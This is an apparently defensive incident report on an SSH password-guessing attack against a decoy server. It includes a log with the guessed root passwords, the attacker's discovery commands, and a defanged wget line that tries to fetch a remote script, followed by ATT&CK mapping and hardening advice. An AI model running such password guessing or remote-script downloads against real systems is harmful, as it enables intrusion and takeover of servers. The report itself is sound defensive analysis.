title: A guessed root password, then a download attempt
date: 2026-12-24
data: sample

## What happened

One address tried six passwords for `root` in 11 seconds. The sixth worked. It then checked what kind of machine it was on and tried to download a script. The download failed, and the session ended 25 seconds after it began.

## Evidence

The address was `203.0.113.x`. Times are UTC on 24 December 2026.

```
03:12:09  root / 123456     rejected
03:12:11  root / root       rejected
03:12:13  root / 12345678   rejected
03:12:15  root / qwerty     rejected
03:12:17  root / hidden     rejected
03:12:20  root / password   accepted
03:12:22  uname -a
03:12:25  cat /proc/cpuinfo | grep model
03:12:31  wget hxxp://198[.]51[.]100[.]x/setup.sh
03:12:32  download failed
```

Three rules raised alerts: brute force, login then commands, and attempted download.

## Verdict

**True positive.** This was a successful password guess followed by activity on the server, not someone mistyping a password. A person who forgot their password wouldn’t usually check the processor model and fetch a script within 12 seconds of getting in.

**Impact here: none.** The decoy has no real accounts or data, and it can’t reach the internet.

**On a real server: high severity.** The attacker would have had full control as `root`. It should be treated as compromised, even though this download failed.

## ATT&CK technique

- **T1110.001 Password Guessing:** several common passwords tried against one account.
- **T1059.004 Unix Shell:** commands run after the login.
- **T1082 System Information Discovery:** `uname -a` and the processor check. No rule detects this one. It was found by reading the session.
- **T1105 Ingress Tool Transfer:** the `wget` command. It was an attempt only, because nothing was downloaded.

## What a defender should do

Straight away:

1. Take the server off the network, but keep it running if memory evidence is needed.
2. Block the source address and the download address. This buys time, but attackers can change address.
3. Search other servers for logins from the same source and connections to the same download address.
4. Replace every password and key stored on the server, then rebuild it from a clean image.

To prevent it:

1. Turn off SSH password logins and use keys.
2. Turn off direct `root` login.
3. Allow SSH only from known addresses or through a VPN.
4. Alert when a successful login follows several failures from the same source. That is more urgent than failures alone.

## What I’m unsure of

- **What the script does.** It was never downloaded, so calling it malware would be a guess.
- **Whether a person or a program did this.** The steady two-second gaps suggest a program, but don’t prove it.
- **Why it checked the processor.** Attackers who mine cryptocurrency often do this, but it’s also a common first look around.
- **Who was responsible.** The address could belong to another hacked machine.
